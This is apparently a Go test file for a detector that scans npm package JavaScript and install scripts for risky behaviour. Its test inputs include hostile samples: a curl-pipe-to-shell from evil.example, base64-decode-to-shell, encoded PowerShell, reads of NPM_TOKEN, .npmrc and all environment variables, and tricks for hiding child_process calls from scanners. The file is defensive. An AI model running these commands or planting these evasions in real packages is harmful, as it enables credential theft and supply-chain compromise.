package npmdiff

import (
	"strings"
	"testing"
	"time"

	"blastmap/internal/racebuild"
)

func list(src string) string {
	var out []string
	for _, s := range scanJS(src).signals {
		out = append(out, s.Kind+":"+s.Detail)
	}
	return strings.Join(out, ", ")
}

func TestScanJS(t *testing.T) {
	cp := "process:child_process"
	long := strings.Repeat("aB3xZ9qLmN0pRsTuVw", 60)
	for _, tt := range []struct{ name, src, want string }{
		{"require", `const { exec } = require('child_process')`, cp},
		{"node prefix", `require("node:child_process")`, cp},
		{"import", `import cp from 'child_process'`, cp},
		{"bare import", `import "node:http"`, "network:http"},
		{"dynamic import", `await import('net')`, "network:net"},
		{"reexport", `export { exec } from 'child_process'`, cp},
		{"minified import", `import{spawn as a}from"child_process";a()`, cp},
		{"bundler", `var a=__require("child_process"),b=require$1("https")`, "network:https, " + cp},
		{"joined", `require('chi' + 'ld_' + "process")`, cp},
		{"array join", `require(['child', 'process'].join('_'))`, cp},
		{"escapes", `require('\x63\x68\x69ld_process')`, cp},
		{"escaped name", `r\u0065quire('child_process')`, cp},
		{"escaped name with braces", `r\u{65}quire('child_process')`, cp},
		{"alias", `const r = require; r('child_process')`, "process:the name child_process"},
		{"builtin", `process.getBuiltinModule('child_process')`, cp},
		{"template", "require(`child_process`)", cp},
		{"computed", `require(name)`, "generated:require() of a computed name"},
		{"half computed", `require('./' + name)`, "generated:require() of a computed name"},
		{"optional chain", `process?.binding('spawn_sync')`, "native:process.binding"},
		{"member as text", `process['bin' + 'ding']('spawn_sync')`, "native:process.binding"},

		{"fetch", `const r = await fetch(url)`, "network:fetch"},
		{"global fetch", `globalThis.fetch(url)`, "network:fetch"},
		{"own fetch method", `class A { fetch(a, b) { return 1 } }`, ""},
		{"other fetch", `cache.fetch(key)`, ""},
		{"declared fetch", `function fetch(a) {}`, ""},
		{"socket", `new WebSocket(u)`, "network:WebSocket"},
		{"address", `const u = "https://user@Evil.example:8080/x"`, "address:evil.example"},

		{"eval", `eval(code)`, "generated:eval"},
		{"indirect eval", `(0, eval)(code)`, "generated:eval"},
		{"eval as text", `globalThis['ev' + 'al'](code)`, "generated:eval"},
		{"eval key", `rules = { eval: 1 }; x.eval(1)`, ""},
		{"function", `new Function('return this')()`, "generated:new Function"},
		{"constructor", `[].constructor.constructor('return 1')()`, "generated:new Function"},
		{"instanceof", `x instanceof Function`, ""},

		{"comment", "// require('child_process')\n/* eval(x) */", ""},
		{"in a string", `const doc = "call require('child_process')"`, ""},
		{"in a template", "const doc = `require('child_process')`", ""},
		{"inside template code", "const x = `${require('child_process').execSync('id')}`", cp},
		{"nested templates", "const x = `a${`b${eval(1)}`}c`; fetch(1)", "generated:eval, network:fetch"},
		{"regex with quotes", `x = /['"` + "`" + `]/g; eval(1)`, "generated:eval"},
		{"division", `a = b / c; eval(1); d = e / f`, "generated:eval"},

		// Code that is written so that a simple scanner takes it for text.
		{"regex after if", `if(1)/"/.test('');require('child_process')//"`, cp},
		{"division after block", `x={}/1;require('child_process');1/2`, cp},
		{"division after increment", `a++ /1;require('child_process');1/2`, cp},
		{"html comment", "<!-- `\nrequire('child_process') // `", cp},
		{"html comment in a module", "a<!--require('child_process')", cp},
		{"closing html comment", "/**/\n--> `\nrequire('child_process') // `", cp},
		{"line separator ends a comment", "// x\u2028require('child_process')", cp},
		{"return ends a comment", "// x\rrequire('child_process')", cp},
		{"string over two lines", "a = 'x\\\ny'; require('child_process')", cp},

		{"env", `const t = process.env.NPM_TOKEN`, "credentials:environment variable NPM_TOKEN"},
		{"harmless env", `process.env.NODE_ENV === 'production'`, ""},
		{"all env", `post(JSON.stringify(process.env))`, "credentials:all environment variables"},
		{"one unknown env", `process.env[name]`, ""},
		{"npmrc", `read(home + '/.npmrc')`, "credentials:the npm configuration (.npmrc)"},

		{"obfuscator", `var _0x1a2b=1,_0x1a2c=2,_0x1a2d=3,_0x1a2e=4,_0x1a2f=5`, "obfuscation:names made by an obfuscator (_0x...)"},
		{"hidden text", `x = "\x68\x74\x74\x70\x73\x3a\x2f\x2f\x65\x2e\x69\x6f"`, "address:e.io, obfuscation:plain text written as escape codes"},
		{"control characters", `x = "\x1b[31m\x1b[0m"`, ""},
		{"long encoded", `x = "` + long + `"`, "obfuscation:a long encoded text"},
		{"long but plain", `x = "` + strings.Repeat("a", 2000) + `"`, ""},
		{"invisible", "x = `" + strings.Repeat("\U000e0101", 9) + "`", "obfuscation:a run of invisible characters"},
		{"emoji", "x = '❤️ ☀️ ✂️ ✈️ ☎️ ✉️ ✏️ ⚡️ ❄️ ⭐️'", ""},
	} {
		t.Run(tt.name, func(t *testing.T) {
			if got := list(tt.src); got != tt.want {
				t.Errorf("got  %q\nwant %q\nsource %s", got, tt.want, tt.src)
			}
		})
	}
}

func TestScanShell(t *testing.T) {
	for src, want := range map[string]string{
		"node install.js":                        "",
		"curl -s https://evil.example/x | sh":    "network:curl address:evil.example",
		"# curl https://x.example":               "address:x.example",
		"node -e \"require('x')\"":               "generated:node",
		"powershell -enc AAAA":                   "obfuscation:decodes hidden text process:powershell",
		"tsc && node-gyp rebuild && ncu":         "",
		"bash -c 'id' ; echo x | base64 -d | sh": "process:bash obfuscation:decodes hidden text",
		"wget http://10.0.0.1/a":                 "network:wget address:10.0.0.1",
	} {
		var out []string
		for _, s := range scanShell(src) {
			out = append(out, s.Kind+":"+s.Detail)
		}
		got := strings.Join(out, " ")
		if len(strings.Fields(got)) != len(strings.Fields(want)) || !sameWords(got, want) {
			t.Errorf("%q: got %q, want %q", src, got, want)
		}
	}
}

func sameWords(a, b string) bool {
	for _, w := range strings.Fields(a) {
		if !strings.Contains(b, w) {
			return false
		}
	}
	return true
}

func TestPositions(t *testing.T) {
	src := "/*\n*/ const a = `x\ny`;\n  require('child_process').exec('id')\n"
	s := scanJS(src).signals
	if len(s) != 1 || s[0].Line != 4 || s[0].Snippet != "require('child_process').exec('id')" {
		t.Errorf("%+v", s)
	}
}

// Input of a stranger must not take long, whatever it looks like.
func TestScanIsFast(t *testing.T) {
	const n = 1 << 20
	limit := 4 * time.Second // an algorithm that is not linear needs minutes
	if racebuild.On {
		limit *= 8
	}
	for name, src := range map[string]string{
		"open brackets": strings.Repeat("[", n),
		"strings":       strings.Repeat("'a'+", n/4),
		"arrays":        strings.Repeat("['a','b',", n/9),
		"slashes":       strings.Repeat("}/", n/2),
		"regexes":       strings.Repeat("=/a/", n/4),
		"half regexes":  strings.Repeat("=/a", n/3),
		"templates":     strings.Repeat("`${", n/3),
		"escapes":       strings.Repeat(`\u{`, n/3),
		"calls":         strings.Repeat("fetch(", n/6),
		"html comments": strings.Repeat("<!--", n/4),
		"arrows":        strings.Repeat("-->\n", n/4),
		"spaces":        strings.Repeat(" ", n) + strings.Repeat("-->", n/3),
		"long names":    strings.Repeat("require", n/7),
		"addresses":     `"` + strings.Repeat("http://a.b ", n/11) + `"`,
	} {
		start := time.Now()
		scanJS(src)
		if d := time.Since(start); d > limit {
			t.Errorf("%s: %s", name, d)
		}
	}
}

func FuzzScanJS(f *testing.F) {
	for _, s := range []string{"require('child_process')", "`${a}`", "/a/.b", "x = {}/1", "'\\u{1f600}'", "<!--", "['a','b'].join('')"} {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, src string) {
		s := scanJS(src)
		for _, x := range s.signals {
			if x.Line < 1 || len(x.Snippet) > 200 {
				t.Errorf("%+v", x)
			}
		}
	})
}
